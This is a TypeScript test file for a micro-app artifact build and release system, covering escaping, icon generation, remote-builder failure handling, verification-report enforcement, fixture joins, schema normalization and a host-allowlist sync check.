  const dir = await mkdtemp(join(tmpdir(), 'briand-branded-artifact-'));
  const store = new MicroAppArtifactStore({
    rootDir: join(dir, 'artifacts'),
    sandbox: new WorkerSandboxManager({ lotsBaseDir: join(dir, 'sandbox'), useBwrap: false }),
  });
  try {
    const pkg = sampleAppPackage();
    pkg.manifest = {
      ...pkg.manifest,
      appId: 'app-branded-1234',
      name: `Mom's <Recipes> & "Map"`,
      description: 'Track weekend family recipes & venues.',
    };
    pkg.source = {
      ...pkg.source,
      css: [
        '/* --bg: #000000; --accent: #ff00ff; */',
        '.quote::before { content: "/* keep"; }',
        '.toast { --bg: #dc2626; --accent: #dc2626; }',
        '@media not (prefers-color-scheme: dark) { :root { --ground: #faf6ef; --accent: #10b981; } }',
        ':root[data-theme=dark] { --bg: #14171f; --accent: #34d399; }',
        '.quote::after { content: "*/"; }',
        'main { padding: 16px; }',
      ].join('\n'),
    };

    const artifact = await store.build(pkg);
    const byPath = new Map(artifact.files.map(file => [file.path, Buffer.from(file.data, 'base64')]));

    const indexHtml = byPath.get('index.html')!.toString('utf8');
    assert.match(indexHtml, /<title>Mom&#39;s &lt;Recipes&gt; &amp; &quot;Map&quot;<\/title>/);
    assert.match(indexHtml, /<meta name="viewport" content="width=device-width,initial-scale=1">/);
    assert.doesNotMatch(indexHtml, /viewport-fit=cover/);
    assert.match(indexHtml, /<link rel="icon" type="image\/svg\+xml" href="\.\/icon\.svg">/);
    assert.match(indexHtml, /<link rel="apple-touch-icon" sizes="192x192" href="\.\/icon-192\.png">/);
    assert.match(indexHtml, /<meta name="theme-color" content="#faf6ef" media="\(prefers-color-scheme: light\)">/);
    assert.match(indexHtml, /<meta name="theme-color" content="#14171f" media="\(prefers-color-scheme: dark\)">/);
    assert.match(indexHtml, /calc\(14px \+ env\(safe-area-inset-bottom,0px\)\)/);
    // Keep microapps opening in the real browser (no standalone PWA chrome removal or split iOS storage).
    assert.doesNotMatch(indexHtml, /apple-mobile-web-app-capable|rel="manifest"/);
    assert.equal(byPath.has('manifest.webmanifest'), false);
    assert.equal(byPath.has('icon-512.png'), false);

    // App bundle passes the branded app icon to BrowserConnectHandler (avoiding 404 /favicon.ico).
    const appJs = byPath.get('app.js')!.toString('utf8');
    assert.match(appJs, /\.\/icon\.svg/);

    const svg = byPath.get('icon.svg')!.toString('utf8');
    assert.match(svg, /^<svg /);
    assert.match(svg, /#10b981/);
    // Mid-bright emerald (#10b981) uses dark ink (#111827) for WCAG AA large-text contrast.
    assert.match(svg, /fill="#111827"/);
    assert.match(svg, />MR</);
    assert.doesNotMatch(svg, /<script/i);

    // Verify real PNG magic signature, IHDR dimensions, and zlib IDAT payload for 192x192 apple-touch-icon.
    const pngSig = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
    const png = byPath.get('icon-192.png')!;
    assert.ok(png.subarray(0, 8).equals(pngSig), 'icon-192.png must start with valid PNG signature');
    assert.equal(png.subarray(12, 16).toString('ascii'), 'IHDR');
    assert.equal(png.readUInt32BE(16), 192);
    assert.equal(png.readUInt32BE(20), 192);
    const idatLen = png.readUInt32BE(33);
    assert.equal(png.subarray(37, 41).toString('ascii'), 'IDAT');
    const rawPixels = inflateSync(png.subarray(41, 41 + idatLen));
    assert.equal(rawPixels.length, 192 * (1 + 192 * 4));

    // Service worker precaches the generated app icons.
    const sw = byPath.get('sw.js')!.toString('utf8');
    assert.match(sw, /icon\.svg/);
    assert.match(sw, /icon-192\.png/);

    // upgradeHostedShell rebuilds legacy shell with icon.svg + icon-192.png and preserves user assets byte-for-byte.
    const legacyShellInput = artifact.files
      .filter(file => !['sw.js', 'icon.svg', 'icon-192.png'].includes(file.path))
      .map(file =>
        releaseFile(
          file.path,
          file.path === 'index.html'
            ? Buffer.from('<!doctype html><script src="./host.js" defer></script>')
            : Buffer.from(file.data, 'base64'),
        ),
      );
    const upgraded = await upgradeHostedShell(legacyShellInput);
    assert.ok(upgraded.some(file => file.path === 'icon.svg'));
    assert.ok(upgraded.some(file => file.path === 'icon-192.png'));
    assert.deepEqual(upgraded.find(file => file.path === 'app.js')!.data, byPath.get('app.js'));

    // verifiedPublicRelease reproduces the exact digest for branded releases with icon.svg + icon-192.png.
    const headersText = byPath.get('_headers')!.toString('utf8');
    const cspLine = headersText.split('\n').find(line => /Content-Security-Policy:/i.test(line))!;
    const csp = cspLine.slice(cspLine.indexOf(':') + 1).trim();
    const expectedDigest = releaseDigest(
      artifact.files.map(file => releaseFile(file.path, Buffer.from(file.data, 'base64'))),
    );
    const mockFetch: typeof fetch = async input => {
      const url = new URL(typeof input === 'string' ? input : input instanceof URL ? input.toString() : input.url);
      const filePath = url.pathname === '/' ? 'index.html' : url.pathname.slice(1);
      const data = byPath.get(filePath);
      if (!data) return new Response('Not found', { status: 404 });
      const headers = new Headers({
        'x-content-type-options': 'nosniff',
        'referrer-policy': 'strict-origin',
        'content-security-policy': csp,
        'content-type': filePath.endsWith('.js')
          ? 'application/javascript'
          : filePath.endsWith('.svg')
            ? 'image/svg+xml'
            : filePath.endsWith('.png')
              ? 'image/png'
              : 'text/html',
      });
      return new Response(new Uint8Array(data), { status: 200, headers });
    };
    const verified = await verifiedPublicRelease(mockFetch, 'https://moms-recipes.on.briand.app', expectedDigest);
    assert.equal(verified.effectiveDigest, expectedDigest);
    assert.ok(verified.files.some(file => file.path === 'icon.svg'));
    assert.ok(verified.files.some(file => file.path === 'icon-192.png'));

    // Backward compatibility: pre-icon 10-file artifacts stored on disk still pass store.read() integrity checks.
    const legacyAppId = 'app-legacy-pre-icon';
    const legacyVersionId = `v-${'9'.repeat(40)}`;
    const legacyFiles = [
      'index.html',
      'host.js',
      'app.js',
      'validator.js',
      'manifest.json',
      'modules.json',
      'fixtures.json',
      'styles.css',
      'sw.js',
      '_headers',
    ].map(name => {
      const data = Buffer.from(`legacy-${name}`);
      return {
        path: name,
        sha256: createHash('sha256').update(data).digest('hex'),
        size: data.length,
        data: data.toString('base64'),
      };
    });
    const legacyArtifact = {
      appId: legacyAppId,
      versionId: legacyVersionId,
      digest: createHash('sha256')
        .update(canonicalJson(legacyFiles.map(({ path, sha256, size }) => ({ path, sha256, size }))))
        .digest('hex'),
      files: legacyFiles,
      sourceArchive: 'legacy',
    };
    const legacyDir = join(dir, 'artifacts', legacyAppId, legacyVersionId);
    await mkdir(legacyDir, { recursive: true });
    await writeFile(join(legacyDir, 'artifact.json'), JSON.stringify(legacyArtifact));
    const readLegacy = await store.read(legacyAppId, legacyVersionId);
    assert.equal(readLegacy.digest, legacyArtifact.digest);
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('MicroAppArtifactStore remoteBuilderUrl classifies persistent 503 as APP_BUILDER_UNAVAILABLE and respects caller abort and deadline', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'briand-remote-503-'));
  try {
    let calls = 0;
    const store = new MicroAppArtifactStore({
      rootDir: join(dir, 'artifacts'),
      sandbox: new WorkerSandboxManager({ lotsBaseDir: join(dir, 'sandbox'), useBwrap: false }),
      remoteBuilderUrl: 'https://builder.internal/build',
      remoteBuilderTimeoutMs: 10_000,
      remoteBuilderFetch: async () => {
        calls += 1;
        return new Response('unavailable', { status: 503 });
      },
    });
    await assert.rejects(store.build(sampleAppPackage()), (err: unknown) => {
      assert.ok(err instanceof MicroAppBuildError);
      assert.equal(err.code, 'APP_BUILDER_UNAVAILABLE');
      assert.equal(err.status, 503);
      return true;
    });
    assert.equal(calls, 2);

    // Caller abort signal cancels immediately without retrying.
    const abortController = new AbortController();
    abortController.abort(new Error('cancelled'));
    await assert.rejects(store.build(sampleAppPackage(), { signal: abortController.signal }), /cancelled|abort/i);
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('MicroAppArtifactStore enforces affirmative complete verification on remote and cached builds while preserving historical reads', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'briand-remote-verify-'));
  try {
    const localBuilder = new MicroAppArtifactStore({
      rootDir: join(dir, 'local-artifacts'),
      sandbox: new WorkerSandboxManager({ lotsBaseDir: join(dir, 'local-sandbox'), useBwrap: false }),
      capturePreviews: false,
    });
    const basePkg = sampleAppPackage();
    const pkgWithChecks = {
      ...basePkg,
      verificationChecks: [
        {
          id: 'check-list',
          description: 'View holdings',
          steps: [],
          expect: [{ kind: 'text_visible' as const, text: 'DEMO' }],
        },
      ],
    };
    const rawBuilt = await localBuilder.build(pkgWithChecks);

    let nextVerification: unknown = undefined;
    const remoteStore = new MicroAppArtifactStore({
      rootDir: join(dir, 'remote-artifacts'),
      sandbox: new WorkerSandboxManager({ lotsBaseDir: join(dir, 'remote-sandbox'), useBwrap: false }),
      remoteBuilderUrl: 'https://builder.internal/build',
      remoteBuilderTimeoutMs: 10_000,
      remoteBuilderFetch: async () =>
        new Response(
          JSON.stringify({
            ok: true,
            artifact: {
              ...rawBuilt,
              ...(nextVerification !== undefined ? { verification: nextVerification } : { verification: undefined }),
            },
          }),
          { status: 200, headers: { 'Content-Type': 'application/json' } },
        ),
    });

    const badReports: Array<{ label: string; report: unknown; code: string }> = [
      { label: 'missing report', report: undefined, code: 'APP_VERIFIER_UNAVAILABLE' },
      {
        label: 'skipped report',
        report: {
          status: 'skipped',
          structuralPassed: false,
          requiredViews: [],
          requestedCheckIds: ['check-list'],
          executedCheckIds: [],
          passedCheckIds: [],
          failedChecks: [],
          timedOut: false,
        },
        code: 'APP_VERIFIER_UNAVAILABLE',
      },
      {
        label: 'timed-out verified report with zero executed checks',
        report: {
          status: 'verified',
          structuralPassed: true,
          requiredViews: [
            { id: 'desktop-overview', completed: true },
            { id: 'mobile-overview', completed: true },
          ],
          requestedCheckIds: ['check-list'],
          executedCheckIds: [],
          passedCheckIds: [],
          failedChecks: [],
          timedOut: true,
        },
        code: 'APP_VERIFICATION_TIMEOUT',
      },
      {
        label: 'incomplete required views',
        report: {
          status: 'verified',
          structuralPassed: true,
          requiredViews: [{ id: 'desktop-overview', completed: true }],
          requestedCheckIds: ['check-list'],
          executedCheckIds: ['check-list'],
          passedCheckIds: ['check-list'],
          failedChecks: [],
          timedOut: false,
        },
        code: 'APP_VERIFIER_UNAVAILABLE',
      },
      {
        label: 'wrong check IDs',
        report: {
          status: 'verified',
          structuralPassed: true,
          requiredViews: [
            { id: 'desktop-overview', completed: true },
            { id: 'mobile-overview', completed: true },
          ],
          requestedCheckIds: ['other-check'],
          executedCheckIds: ['other-check'],
          passedCheckIds: ['other-check'],
          failedChecks: [],
          timedOut: false,
        },
        code: 'APP_VERIFIER_UNAVAILABLE',
      },
    ];

    for (const tc of badReports) {
      nextVerification = tc.report;
      await assert.rejects(
        remoteStore.build(pkgWithChecks),
        (err: unknown) => err instanceof MicroAppBuildError && err.code === tc.code,
        `Expected ${tc.label} to be rejected with ${tc.code}`,
      );
    }

    // Complete matching verification report succeeds and caches cleanly.
    nextVerification = {
      status: 'verified',
      structuralPassed: true,
      requiredViews: [
        { id: 'desktop-overview', completed: true },
        { id: 'mobile-overview', completed: true },
      ],
      requestedCheckIds: ['check-list'],
      executedCheckIds: ['check-list'],
      passedCheckIds: ['check-list'],
      failedChecks: [],
      timedOut: false,
    };
    const ok = await remoteStore.build(pkgWithChecks);
    assert.equal(ok.verification?.status, 'verified');

    // A cached artifact missing verification cannot satisfy a verification-enabled build,
    // while read() still succeeds for historical versions without verification.
    const cachePath = join(dir, 'remote-artifacts', ok.appId, ok.versionId, 'artifact.json');
    const { verification: _omitted, ...legacyDisk } = ok;
    await writeFile(cachePath, JSON.stringify(legacyDisk));
    const historicalRead = await remoteStore.read(ok.appId, ok.versionId);
    assert.equal(historicalRead.digest, ok.digest);
    assert.equal(historicalRead.verification, undefined);

    // Calling build() with a verification-enabled store must NOT accept the unverified cached artifact!
    nextVerification = undefined;
    await assert.rejects(
      remoteStore.build(pkgWithChecks),
      (err: unknown) => err instanceof MicroAppBuildError && err.code === 'APP_VERIFIER_UNAVAILABLE',
    );
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('Step 7 (Topics 6B, 8, 9): CID fixtures, cross-module RecordReference joins, upgraded normalization, forward-compatible patch, and briand-ref integrity', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'briand-step7-'));
  const store = new MicroAppArtifactStore({
    rootDir: join(dir, 'artifacts'),
    sandbox: new WorkerSandboxManager({ lotsBaseDir: join(dir, 'sandbox'), useBwrap: false }),
  });
  try {
    // 1. CID-format demo recordIds, hierarchical contextIds, dataCids, and cross-module RecordReference joins.
    const goals = findModule('goals')!.bundle;
    const bookmarks = findModule('bookmarks')!.bundle;
    const input = sampleAppPackage();
    input.modules = [
      { ...goals, paths: protocolPaths(goals) },
      { ...bookmarks, paths: protocolPaths(bookmarks) },
    ];
    input.manifest.bindings = [
      {
        module: goals.definition.module,
        fingerprint: createHash('sha256').update(moduleFingerprintSource(goals)).digest('hex'),
        paths: ['goal', 'goal/progress'],
        permissions: ['read', 'write'],
      },
      {
        module: bookmarks.definition.module,
        fingerprint: createHash('sha256').update(moduleFingerprintSource(bookmarks)).digest('hex'),
        paths: ['bookmark', 'folder', 'folder/entry'],
        permissions: ['read'],
      },
    ];
    input.source.tsx = `import React from 'react'; export default function App() { return <main>Joined</main>; }`;
    const artifact = await store.build(input);
    const fixtures = JSON.parse(
      Buffer.from(artifact.files.find(f => f.path === 'fixtures.json')!.data, 'base64').toString('utf8'),
    );
    const goalRows = fixtures[`${goals.definition.module}#goal`];
    const progressRows = fixtures[`${goals.definition.module}#goal/progress`];
    const bookmarkRows = fixtures[`${bookmarks.definition.module}#bookmark`];
    const folderEntryRows = fixtures[`${bookmarks.definition.module}#folder/entry`];

    assert.equal(goalRows.length, 3);
    for (let i = 0; i < 3; i++) {
      assert.match(goalRows[i].id, SYNTHETIC_CID_RE);
      assert.match(goalRows[i].dataCid, SYNTHETIC_CID_RE);
      assert.equal(goalRows[i].contextId, goalRows[i].id);
      assert.match(progressRows[i].id, SYNTHETIC_CID_RE);
      assert.equal(progressRows[i].parentContextId, goalRows[i].contextId);
      assert.equal(progressRows[i].contextId, `${goalRows[i].id}/${progressRows[i].id}`);
      // Cross-module join: goals#goal.resources points to the exact emitted bookmark row CID + contextId.
      assert.deepEqual(goalRows[i].data.resources, [
        {
          recordId: bookmarkRows[i].id,
          moduleUri: bookmarks.definition.module,
          modulePath: 'bookmark',
          contextId: bookmarkRows[i].contextId,
        },
      ]);
      // Intra-module join: bookmarks#folder/entry.bookmark replaces placeholder "example-record" with real bookmark CID.
      assert.equal(folderEntryRows[i].data.bookmark.recordId, bookmarkRows[i].id);
      assert.equal(folderEntryRows[i].data.bookmark.moduleUri, bookmarks.definition.module);
      assert.equal(folderEntryRows[i].data.bookmark.modulePath, 'bookmark');
      assert.equal(folderEntryRows[i].data.bookmark.contextId, bookmarkRows[i].contextId);
    }

    // 2. Upgraded normalizeRecordForSchema: $ref, empty optional {} and null pruning, and user-statement source default.
    const schemaWithRefs = {
      type: 'object',
      required: ['title', 'source'],
      additionalProperties: false,
      definitions: {
        money: {
          type: 'object',
          required: ['amount', 'currency'],
          additionalProperties: false,
          properties: {
            amount: { type: 'number' },
            currency: { type: 'string' },
          },
        },
        sourceDef: {
          type: 'object',
          required: ['kind', 'observedAt'],
          additionalProperties: false,
          properties: {
            kind: { type: 'string', enum: ['user-statement', 'import'] },
            observedAt: { type: 'string', format: 'date-time' },
          },
        },
      },
      properties: {
        title: { type: 'string' },
        budget: { $ref: '#/definitions/money' },
        notes: { type: 'string' },
        tags: { type: 'array', items: { type: 'string' } },
        source: { $ref: '#/definitions/sourceDef' },
      },
    };
    const normalized = normalizeRecordForSchema(
      {
        title: 'Trip',
        budget: { amount: '', currency: '' },
        notes: null,
        tags: ['summer', '', null],
      },
      schemaWithRefs,
      undefined,
      '2026-07-01T12:00:00.000Z',
    );
    assert.deepEqual(normalized, {
      title: 'Trip',
      tags: ['summer'],
      source: { kind: 'user-statement', observedAt: '2026-07-01T12:00:00.000Z' },
    });

    const normalizedWithBudget = normalizeRecordForSchema(
      {
        title: 'Trip',
        budget: { amount: '450.5', currency: 'USD' },
      },
      schemaWithRefs,
      undefined,
      '2026-07-01T12:00:00.000Z',
    );
    assert.deepEqual(normalizedWithBudget.budget, { amount: 450.5, currency: 'USD' });

    // 3. Forward-compatible patch preserves untouched unknown fields added by additive in-place module upgrades.
    const existingLive = {
      title: 'Trip',
      notes: 'Old note',
      priority: 'high', // Added in a newer additive schema revision unknown to this app.
      source: { kind: 'user-statement', observedAt: '2026-07-01T12:00:00.000Z' },
    };
    const patched = prepareForwardCompatiblePatch(existingLive, { notes: 'Updated note' }, schemaWithRefs, undefined, {
      mode: 'merge',
      nowIso: '2026-07-02T12:00:00.000Z',
    });
    assert.equal('priority' in patched.toValidate, false);
    assert.equal(patched.toWrite.priority, 'high');
    assert.equal(patched.toWrite.notes, 'Updated note');
    assert.equal(patched.toWrite.title, 'Trip');
    // Brand-new hallucinated field stays in toValidate so strict schema validation rejects it.
    const invalidPatch = prepareForwardCompatiblePatch(existingLive, { bogusField: 123 }, schemaWithRefs, undefined, {
      mode: 'merge',
    });
    assert.equal(invalidPatch.toValidate.bogusField, 123);

    // 4. Live/demo briand-ref integrity validation catches dangling foreign keys & self-references.
    const refSchema = {
      type: 'object',
      properties: {
        entryId: { type: 'string' },
        categoryId: { type: 'string', $comment: 'briand-ref:category.categoryId' },
        parentEntryId: { type: 'string', $comment: 'briand-ref:entry.entryId' },
      },
    };
    const lookup = async (targetType: string, targetField: string) => {
      if (targetType === 'category' && targetField === 'categoryId') return new Set(['cat-1', 'cat-2']);
      if (targetType === 'entry' && targetField === 'entryId') return new Set(['ent-1']);
      return new Set<string>();
    };
    await validateBriandRefs(
      { entryId: 'ent-2', categoryId: 'cat-1', parentEntryId: 'ent-1' },
      refSchema,
      lookup,
      undefined,
      'entry',
    );
    await assert.rejects(
      validateBriandRefs({ entryId: 'ent-2', categoryId: 'cat-missing' }, refSchema, lookup, undefined, 'entry'),
      /category\.categoryId "cat-missing" was not found/,
    );
    await assert.rejects(
      validateBriandRefs(
        { entryId: 'ent-1', categoryId: 'cat-1', parentEntryId: 'ent-1' },
        refSchema,
        lookup,
        undefined,
        'entry',
      ),
      /cannot reference this record itself/,
    );

    // 5. Preview mutations generate valid base32lower CIDv1 IDs and support cascading delete.
    const demoStore: Record<string, any[]> = structuredClone(fixtures);
    const created = writePreviewRecord(
      demoStore,
      'records.create',
      { path: 'goal', immutable: false },
      { module: goals.definition.module, path: 'goal', data: { name: 'Learn Rust', state: 'active' } },
    );
    assert.match(created.recordId, SYNTHETIC_CID_RE);
    const createdChild = writePreviewRecord(
      demoStore,
      'records.create',
      { path: 'goal/progress', parentPath: 'goal', immutable: false },
      {
        module: goals.definition.module,
        path: 'goal/progress',
        parentContextId: created.contextId,
        data: { recordedAt: '2026-07-01T12:00:00Z' },
      },
    );
    assert.match(createdChild.recordId, SYNTHETIC_CID_RE);
    deletePreviewRecord(demoStore, goals.definition.module, { path: 'goal', immutable: false }, created.recordId, true);
    assert.equal(
      demoStore[`${goals.definition.module}#goal`].some(r => r.id === created.recordId),
      false,
    );
    assert.equal(
      demoStore[`${goals.definition.module}#goal/progress`].some(r => r.id === createdChild.recordId),
      false,
    );
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('template/build.mjs CURATED_PUBLIC_SERVICE_HOSTS stays in sync with PUBLIC_KEYLESS_SERVICES', async () => {
  const buildSource = await readFile(join(MICROAPP_TEMPLATE_DIR, 'build.mjs'), 'utf8');
  const hostsMatch = /const CURATED_PUBLIC_SERVICE_HOSTS = new Set\(\[([\s\S]*?)\]\);/.exec(buildSource);
  const suffixesMatch = /const CURATED_PUBLIC_SERVICE_SUFFIXES = \[([\s\S]*?)\];/.exec(buildSource);
  assert.ok(hostsMatch, 'CURATED_PUBLIC_SERVICE_HOSTS block must exist in template/build.mjs');
  assert.ok(suffixesMatch, 'CURATED_PUBLIC_SERVICE_SUFFIXES block must exist in template/build.mjs');

  const extractQuoted = (block: string) => [...block.matchAll(/'([^']+)'/g)].map(m => m[1].toLowerCase());
  const buildHosts = new Set(extractQuoted(hostsMatch[1]));
  const buildSuffixes = extractQuoted(suffixesMatch[1]);
  const isApprovedByBuild = (host: string) => buildHosts.has(host) || buildSuffixes.some(s => host.endsWith(s));

  const expectedExactHosts = new Set<string>();
  for (const entry of PUBLIC_KEYLESS_SERVICES) {
    const probeHost = new URL(entry.probeUrl).hostname.toLowerCase();
    assert.equal(
      isApprovedByBuild(probeHost),
      true,
      `PUBLIC_KEYLESS_SERVICES entry "${entry.id}" host "${probeHost}" must be approved in template/build.mjs`,
    );
    if (entry.url.includes('{s}.')) {
      const expectedSuffix = probeHost.slice(probeHost.indexOf('.'));
      assert.ok(
        buildSuffixes.includes(expectedSuffix),
        `Subdomain service "${entry.id}" suffix "${expectedSuffix}" must appear in CURATED_PUBLIC_SERVICE_SUFFIXES`,
      );
    } else {
      expectedExactHosts.add(probeHost);
    }
    for (const noteUrl of entry.notes.match(/https:\/\/[^\s),]+/g) ?? []) {
      const companionHost = new URL(noteUrl.replace(/\{[^}]+\}/g, 'example')).hostname.toLowerCase();
      expectedExactHosts.add(companionHost);
      assert.equal(
        isApprovedByBuild(companionHost),
        true,
        `Companion host "${companionHost}" from "${entry.id}" notes must be approved in template/build.mjs`,
      );
    }
  }

  // Bidirectional check: no orphan/stale host in CURATED_PUBLIC_SERVICE_HOSTS missing from PUBLIC_KEYLESS_SERVICES.
  for (const host of buildHosts) {
    assert.ok(
      expectedExactHosts.has(host),
      `CURATED_PUBLIC_SERVICE_HOSTS entry "${host}" in template/build.mjs is not backed by PUBLIC_KEYLESS_SERVICES`,
    );
  }
});
